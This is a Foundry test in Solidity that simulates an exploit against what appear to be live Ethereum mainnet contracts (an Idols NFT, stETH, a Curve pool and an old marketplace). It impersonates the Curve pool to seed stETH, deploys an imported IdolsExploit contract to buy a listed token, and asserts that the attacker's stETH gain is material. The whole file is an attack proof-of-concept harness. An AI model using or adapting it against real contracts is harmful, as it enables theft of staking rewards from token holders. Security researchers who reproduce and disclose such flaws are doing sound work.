// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
import {IdolsExploit} from "../src/IdolsExploit.sol";

interface IIdolT {
    function ownerOf(uint256) external view returns(address);
    function balanceOf(address) external view returns(uint256);
    function rewardPerGod() external view returns(uint256);
    function allocatedStethRewards() external view returns(uint256);
    function stethPrincipalBalance() external view returns(uint256);
    function updateRewardPerGod() external;
    function transferFrom(address,address,uint256) external;
}
interface IStethT { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); }
contract PackageSimTest is Test {
    address constant IDOL=0x439cac149B935AE1D726569800972E1669d17094;
    address constant STETH=0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
    address constant CURVE=0xDC24316b9AE028F1497c275EB9192a3Ea0f67022;
    address constant OLD_MP=0x0dD5A35fe4cd65FE7928c7b923902b43d6ea29E7;
    uint256 constant TOKEN_ID=521;
    address constant OWNER=address(0xA11CE);
    function test_package_sim() public {
        IIdolT idol=IIdolT(IDOL); IStethT steth=IStethT(STETH);
        uint256 bal=steth.balanceOf(IDOL); uint256 prin=idol.stethPrincipalBalance(); uint256 alloc=idol.allocatedStethRewards();
        uint256 unalloc=bal>prin+alloc?bal-prin-alloc:0;
        uint256 delta=unalloc>=0.1 ether?0:vm.envOr("SIM_DELTA_WEI",uint256(170378036155484750));
        if(delta>0) { vm.prank(CURVE); require(steth.transfer(IDOL,delta)); }
        (address seller,uint256 price,)=IMpSim(OLD_MP).godListings(TOKEN_ID);
        require(price>0 && seller==idol.ownerOf(TOKEN_ID),"listing not live");
        uint256 st0=steth.balanceOf(OWNER);
        new IdolsExploit{value:price}(OWNER,OLD_MP,TOKEN_ID);
        uint256 gain=steth.balanceOf(OWNER)-st0;
        emit log_named_uint("sim_delta",delta);
        emit log_named_uint("listed_price_wei",price);
        emit log_named_uint("attacker_steth_gain",gain);
        emit log_named_uint("attacker_idols",idol.balanceOf(OWNER));
        assertGt(gain,0.05 ether,"package sim gain material");
        assertEq(idol.balanceOf(OWNER),1,"one idol retained");
    }
    receive() external payable {}
}
interface IMpSim { function godListings(uint256) external view returns(address,uint256,address); }
